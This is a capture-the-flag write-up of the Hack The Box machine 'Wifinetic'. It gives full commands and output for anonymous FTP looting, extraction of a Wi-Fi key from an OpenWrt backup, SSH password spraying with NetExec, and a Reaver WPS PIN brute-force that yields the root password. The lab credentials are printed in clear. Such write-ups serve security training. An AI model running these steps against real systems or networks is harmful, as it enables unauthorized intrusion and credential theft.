
HackTheBox – Wifinetic Writeup
![](images/1.png)
Target: Wifinetic
Platform: Hack The Box
Difficulty: Easy
Operating System: Linux
Attack Path: Anonymous FTP → OpenWrt Backup → SSH Access → WPS PIN Recovery → Root Access
1. Introduction
Wifinetic is an easy-rated Linux machine on Hack The Box. The box focuses on wireless networking concepts, particularly Wi-Fi Protected Setup (WPS), and demonstrates how insecure configurations can expose sensitive credentials.

The initial enumeration reveals an FTP service that allows anonymous access. Inside the FTP directory, we discover an OpenWrt backup containing wireless configuration files. One of these files exposes a Wi-Fi pre-shared key (PSK), which also works as the password for the netadmin account over SSH.

After gaining an initial shell, further enumeration reveals several wireless interfaces and an interesting binary called reaver with Linux capabilities. Reaver is a WPS auditing tool that can recover the wireless network's PSK by exploiting weaknesses in WPS PIN authentication.

The recovered wireless password turns out to be the root password, allowing us to obtain full control of the machine.

2. Reconnaissance
2.1 Initial Port Scan
I started by performing a full TCP port scan using Nmap to identify the services exposed by the target.

Attacker Machine:
iamwhoiam@stp369:~$ nmap -p- --min-rate 10000 10.10.11.247


Results:
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
53/tcp open  domain


Three TCP ports were identified:
- 21 – FTP: File Transfer Protocol.
- 22 – SSH: Secure Shell.
- 53 – DNS: Domain Name System.
Next, I performed service and version detection against the discovered ports.
iamwhoiam@stp369:~$ nmap -sC -sV -p 21,22,53 10.10.11.247


Results:
PORT   STATE SERVICE    VERSION
21/tcp open  ftp        vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed
| -rw-r--r-- 1 ftp ftp       4434 MigrateOpenWrt.txt
| -rw-r--r-- 1 ftp ftp    2501210 ProjectGreatMigration.pdf
| -rw-r--r-- 1 ftp ftp      60857 ProjectOpenWRT.pdf
| -rw-r--r-- 1 ftp ftp      40960 backup-OpenWrt-2023-07-26.tar
| -rw-r--r-- 1 ftp ftp      52946 employees_wellness.pdf

22/tcp open  ssh        OpenSSH 8.2p1 Ubuntu
53/tcp open  tcpwrapped


The most interesting discovery is that FTP permits anonymous authentication. This means we can potentially download files without knowing any credentials.

The SSH version also suggests that the target is running Ubuntu 20.04.
2.2 UDP Enumeration
I also performed a small UDP scan to identify potentially exposed UDP services.
iamwhoiam@stp369:~$ sudo nmap -sU --top-ports 10 10.10.11.247


Results:
PORT     STATE         SERVICE
53/udp   open|filtered domain
67/udp   open|filtered dhcps
123/udp  closed        ntp
135/udp  closed        msrpc
137/udp  closed        netbios-ns
138/udp  closed        netbios-dgm
161/udp  closed        snmp
445/udp  closed        microsoft-ds
631/udp  closed        ipp
1434/udp closed        ms-sql-m


DNS and DHCP appear as potentially accessible UDP services. However, the anonymous FTP access is the most promising lead, so I focused on that first.

3. FTP Enumeration – Port 21
3.1 Anonymous Login
Since anonymous FTP access was enabled, I connected to the server without providing a password.
iamwhoiam@stp369:~$ ftp 10.10.11.247


Connected to 10.10.11.247.
220 (vsFTPd 3.0.3)
Name: anonymous
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp>


After successfully authenticating, I listed the available files.
ftp> ls


Files discovered:
MigrateOpenWrt.txt
ProjectGreatMigration.pdf
ProjectOpenWRT.pdf
backup-OpenWrt-2023-07-26.tar
employees_wellness.pdf


The backup archive immediately caught my attention because configuration backups frequently contain credentials, network settings, and other sensitive information.
3.2 Downloading FTP Files
To download everything from the FTP directory, I disabled interactive prompting and used mget.
ftp> prompt off
Interactive mode off.

ftp> mget *


All five files were successfully downloaded to my attacker machine.
3.3 Reviewing the Downloaded Files
After reviewing the downloaded documents, I identified some useful information:
File	Description
employees_wellness.pdf	Employee wellness announcement containing employee information
ProjectGreatMigration.pdf	Internal migration presentation
ProjectOpenWRT.pdf	Proposal discussing the existing OpenWrt infrastructure
MigrateOpenWrt.txt	Migration instructions and technical notes
backup-OpenWrt-2023-07-26.tar	OpenWrt configuration backup

The backup archive was the most important discovery.

4. OpenWrt Backup Analysis
4.1 Extracting the Archive
I extracted the downloaded TAR archive to inspect its contents.
iamwhoiam@stp369:~$ mkdir openwrt_backup
iamwhoiam@stp369:~$ tar -xf backup-OpenWrt-2023-07-26.tar -C openwrt_backup


The extracted directory contained an etc folder with several configuration files.
iamwhoiam@stp369:~$ ls openwrt_backup/etc


config
dropbear
group
hosts
inittab
luci-uploads
nftables.d
opkg
passwd
profile
rc.local
shells
sysctl.conf
uhttpd.crt
uhttpd.key


4.2 Enumerating User Accounts
I checked the backup's passwd file to identify the configured system accounts.
iamwhoiam@stp369:~$ cat openwrt_backup/etc/passwd


Among the listed accounts, the following entry was particularly interesting:
root:x:0:0:root:/root:/bin/ash
netadmin:x:999:999::/home/netadmin:/bin/false


The netadmin account appeared to be associated with network administration.
4.3 Finding Wireless Credentials
Next, I inspected the OpenWrt configuration directory.
iamwhoiam@stp369:~$ ls openwrt_backup/etc/config/


dhcp
dropbear
firewall
luci
network
rpcd
system
ucitrack
uhttpd
wireless


The wireless configuration file was especially interesting.
iamwhoiam@stp369:~$ cat openwrt_backup/etc/config/wireless


Relevant configuration:
config wifi-device 'radio0'
        option type 'mac80211'
        option path 'virtual/mac80211_hwsim/hwsim0'
        option channel 'auto'
        option band '2g'

config wifi-device 'radio1'
        option type 'mac80211'
        option path 'virtual/mac80211_hwsim/hwsim1'
        option channel '36'
        option band '5g'

config wifi-iface 'wifinet0'
        option device 'radio0'
        option mode 'ap'
        option ssid 'OpenWrt'
        option encryption 'psk'
        option key 'VeRyUniUqWiFIPasswrd1!'

config wifi-iface 'wifinet1'
        option device 'radio1'
        option mode 'sta'
        option network 'wwan'
        option ssid 'OpenWrt'
        option encryption 'psk'
        option key 'VeRyUniUqWiFIPasswrd1!'


The configuration revealed:
- Wireless network name (SSID): OpenWrt
- Encryption: WPA-PSK
- Wireless password: VeRyUniUqWiFIPasswrd1!
This password could potentially be reused for another service.

5. DNS Enumeration – Port 53
The documents also revealed the internal domain name:
wifinetic.htb


I added the hostname to my local hosts file.
iamwhoiam@stp369:~$ echo "10.10.11.247 wifinetic.htb" | sudo tee -a /etc/hosts


Since DNS was exposed, I attempted a DNS zone transfer.
iamwhoiam@stp369:~$ dig axfr @10.10.11.247 wifinetic.htb


The query did not provide any useful zone-transfer information. A normal DNS lookup eventually confirmed that the domain resolved to the target IP.
iamwhoiam@stp369:~$ dig @10.10.11.247 wifinetic.htb


DNS enumeration did not reveal another useful entry, so I moved on to testing the recovered password.

6. Initial Foothold – SSH as netadmin
6.1 Password Reuse Testing
The backup provided a list of usernames through the passwd file, along with a potentially valid password.

I decided to test whether the wireless password was reused by any of the system accounts over SSH.

First, I prepared a username list based on the extracted passwd file.
iamwhoiam@stp369:~$ awk -F: '{print $1}' openwrt_backup/etc/passwd > users.txt


Then I tested the credentials using NetExec.
iamwhoiam@stp369:~$ nxc ssh 10.10.11.247 -u users.txt -p 'VeRyUniUqWiFIPasswrd1!' --continue-on-success


Most accounts rejected the password, but one account successfully authenticated.
SSH  10.10.11.247  22  [-] root:VeRyUniUqWiFIPasswrd1!
SSH  10.10.11.247  22  [-] daemon:VeRyUniUqWiFIPasswrd1!
SSH  10.10.11.247  22  [-] ftp:VeRyUniUqWiFIPasswrd1!
SSH  10.10.11.247  22  [+] netadmin:VeRyUniUqWiFIPasswrd1!


The netadmin account was using the same password found in the wireless configuration.
6.2 Connecting Through SSH
With valid credentials identified, I established an SSH connection.
iamwhoiam@stp369:~$ ssh netadmin@10.10.11.247


Welcome to Ubuntu 20.04.6 LTS
netadmin@wifinetic:~$


We now have an initial shell on the target machine.
6.3 Retrieving the User Flag
I checked the user's home directory for the user flag.
netadmin@wifinetic:~$ cat user.txt


User flag obtained

7. Privilege Escalation Enumeration
With the initial shell established, I started enumerating the machine for possible privilege-escalation paths.
7.1 Home Directory Enumeration
First, I inspected the current user's home directory.
netadmin@wifinetic:~$ ls -la


There was nothing particularly useful in the directory.

I also checked the /home directory.
netadmin@wifinetic:~$ ls /home


ayoung33
bwhite3
dmorgan99
dwright27
eroberts25
jallen10
janderson42
jletap77
kgarcia22
lturner56
mickhat
mrobinson78
netadmin
nlee61
owalker17
pharris47
rturner45
sjohnson88
swood93
tcarter90
tclark84


Several other user directories were present, but their SSH directories were not accessible to netadmin.
7.2 Checking /opt
Next, I inspected /opt.
netadmin@wifinetic:~$ ls -la /opt


share


The directory contained the same files that were available through anonymous FTP.
netadmin@wifinetic:~$ ls -la /opt/share


backup-OpenWrt-2023-07-26.tar
MigrateOpenWrt.txt
ProjectGreatMigration.pdf
ProjectOpenWRT.pdf
employees_wellness.pdf


This confirmed that the FTP directory was mapped to /opt/share.
7.3 Checking FTP Configuration
I also reviewed the FTP configuration to understand how anonymous access was configured.
netadmin@wifinetic:~$ grep -v "^#" /etc/vsftpd.conf


Some interesting settings were:
anonymous_enable=yes
local_enable=NO
anon_root=/opt/share/
no_anon_password=YES
anon_mkdir_write_enable=YES


Anonymous FTP access was enabled, while local user authentication was disabled.

8. SUID, SGID and Linux Capabilities
8.1 Searching for SUID and SGID Binaries
The next step was to identify binaries with elevated permissions.

I used the following command:
netadmin@wifinetic:~$ find / -perm -4000 -o -perm -2000 2>/dev/null


The output included several standard Linux binaries:
/usr/sbin/pam_extrausers_chkpwd
/usr/sbin/unix_chkpwd
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/snapd/snap-confine
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/openssh/ssh-keysign
/usr/bin/mount
/usr/bin/sudo
/usr/bin/passwd
/usr/bin/su
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/at
/usr/bin/crontab


Nothing immediately stood out as an unusual SUID-based privilege-escalation opportunity.
8.2 Enumerating Linux Capabilities
I then checked whether any binaries had special Linux capabilities.
netadmin@wifinetic:~$ getcap -r / 2>/dev/null


Results:
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep

/usr/bin/ping = cap_net_raw+ep

/usr/bin/mtr-packet = cap_net_raw+ep

/usr/bin/traceroute6.iputils = cap_net_raw+ep

/usr/bin/reaver = cap_net_raw+ep


The last entry was particularly interesting:
/usr/bin/reaver = cap_net_raw+ep


The reaver binary is a tool used to audit Wi-Fi Protected Setup (WPS) implementations.

Its presence, combined with the wireless interfaces discovered earlier, suggested that wireless networking would be important for privilege escalation.

9. Wireless Interface Enumeration
9.1 Identifying Network Interfaces
I checked the available network interfaces using ifconfig.
netadmin@wifinetic:~$ ifconfig


The machine contained several interfaces:
eth0
lo
mon0
wlan0
wlan1
wlan2


Their general purposes are:
Interface	Purpose
eth0	Main Ethernet interface
lo	Local loopback interface
mon0	Wireless monitor-mode interface
wlan0	Wireless access point
wlan1	Wireless client
wlan2	Additional wireless client

The presence of multiple wireless interfaces was unusual for a standard Linux server.
9.2 Inspecting Wireless Configuration
I checked the wireless configuration file.
netadmin@wifinetic:~$ cat /etc/wpa_supplicant.conf


However, access was denied.
cat: /etc/wpa_supplicant.conf: Permission denied


Although the configuration could not be read directly, the iw utility provided useful information about the wireless devices.
netadmin@wifinetic:~$ iw dev


Relevant output:
phy#2
    Interface mon0
        type monitor

    Interface wlan2
        type managed

phy#1
    Interface wlan1
        ssid OpenWrt
        type managed
        channel 1 (2412 MHz)

phy#0
    Interface wlan0
        ssid OpenWrt
        type AP
        channel 1 (2412 MHz)


This revealed the wireless configuration:
- wlan0 is operating as an access point (AP).
- wlan1 is operating in managed mode and is associated with the OpenWrt network.
- wlan2 is another managed-mode interface.
- mon0 is operating in monitor mode.
The important details for the next step were the AP interface and the monitor-mode interface.

10. Privilege Escalation – WPS PIN Recovery
10.1 Understanding WPS
Wi-Fi Protected Setup (WPS) is a feature designed to make connecting devices to wireless networks easier.

Instead of entering the full Wi-Fi password, users can authenticate using an eight-digit WPS PIN.

However, weaknesses in the original WPS PIN authentication process make it possible to reduce the effective search space significantly.

The PIN is divided into two parts:
- The first four digits are validated separately.
- The next three digits are validated separately.
- The final digit acts as a checksum.
This means an attacker does not need to test all 100 million possible eight-digit combinations.

Reaver takes advantage of this weakness to recover the WPS PIN and, ultimately, the WPA pre-shared key.
10.2 Understanding Reaver
I first executed Reaver without any arguments to inspect its available options.
netadmin@wifinetic:~$ reaver


The tool displayed its required arguments:
Required Arguments:

-i, --interface=<wlan>
    Name of the monitor-mode interface to use

-b, --bssid=<mac>
    BSSID of the target access point


For this attack, we need two important values:
1. The monitor-mode interface.
2. The BSSID (MAC address) of the wireless access point.
From the previous iw dev output, we already know that mon0 is the monitor-mode interface.

The MAC address of wlan0 is:
02:00:00:00:00:00


Therefore, these are the values required by Reaver.
10.3 Running Reaver
Using the discovered interface and access point MAC address, I executed Reaver.
netadmin@wifinetic:~$ reaver -i mon0 -b 02:00:00:00:00:00 -vv


The tool successfully communicated with the access point.
Reaver v1.6.5 WiFi Protected Setup Attack Tool

[+] Waiting for beacon from 02:00:00:00:00:00
[+] Switching mon0 to channel 1
[+] Received beacon from 02:00:00:00:00:00
[+] Trying pin "12345670"

[+] Sending authentication request
[+] Sending association request

[+] Associated with 02:00:00:00:00:00
    (ESSID: OpenWrt)

[+] Received M1 message
[+] Sending M2 message
[+] Received M3 message
[+] Sending M4 message
[+] Received M5 message
[+] Sending M6 message
[+] Received M7 message

[+] Pin cracked in 2 seconds

[+] WPS PIN: '12345670'

[+] WPA PSK: 'WhatIsRealAnDWhAtIsNot51121!'

[+] AP SSID: 'OpenWrt'


WPS PIN recovered
Reaver successfully recovered the wireless credentials.

The recovered WPA password was:
WhatIsRealAnDWhAtIsNot51121!


This was the key discovery that made root access possible.

11. Root Access
11.1 Switching to Root
Since we already had an SSH session as netadmin, I tested whether the recovered wireless password was also the root password.

I used su to switch to the root account.
netadmin@wifinetic:~$ su -


When prompted, I entered the recovered WPA PSK.
Password:
root@wifinetic:~#


Authentication succeeded!

We now have root privileges on the target.

Alternatively, the same credentials can be tested through a new SSH connection:
iamwhoiam@stp369:~$ ssh root@10.10.11.247


11.2 Retrieving the Root Flag
Finally, I navigated to the root directory and retrieved the root flag.
root@wifinetic:~# cat /root/root.txt


Root flag obtained
![](images/2.png)
12. Attack Path Summary
The complete exploitation chain was:
1. Nmap Enumeration
   
   Discovered FTP, SSH and DNS services.
2. Anonymous FTP Access
   
   Downloaded the OpenWrt backup archive.
3. Configuration Analysis
   
   Found the wireless PSK in etc/config/wireless.
4. Password Reuse
   
   Identified the netadmin SSH credentials.
5. Initial Shell
   
   Logged in through SSH as netadmin.
6. Privilege Escalation Enumeration
   
   Discovered wireless interfaces and the Reaver binary with cap_net_raw.
7. WPS PIN Recovery
   
   Used Reaver to recover the wireless password.
8. Root Access
   
   Reused the recovered PSK with su to become root.

13. Important Concepts Learned
Concept	What I learned
Anonymous FTP	FTP can expose sensitive files without authentication.
OpenWrt	Linux-based operating system designed for network devices and routers.
WPA-PSK	A pre-shared key used to authenticate wireless clients.
Password Reuse	The same password can sometimes be valid across different services and accounts.
Linux Capabilities	Capabilities grant specific privileges to executable files.
Monitor Mode	Allows wireless interfaces to monitor Wi-Fi traffic and management frames.
WPS	A wireless authentication feature with weaknesses in PIN-based authentication.
Reaver	A tool used to audit and recover WPS PINs in authorized wireless security testing.

14. Conclusion
Wifinetic demonstrates how multiple small security weaknesses can combine into a complete system compromise.

The initial entry point was anonymous FTP access, which exposed an OpenWrt backup containing wireless credentials. Password reuse then provided SSH access as netadmin.

The privilege-escalation path was particularly interesting because it involved Linux capabilities, virtual wireless interfaces, monitor mode, and WPS PIN recovery using Reaver.

Ultimately, the recovered wireless password was also the root password, allowing complete compromise of the machine.
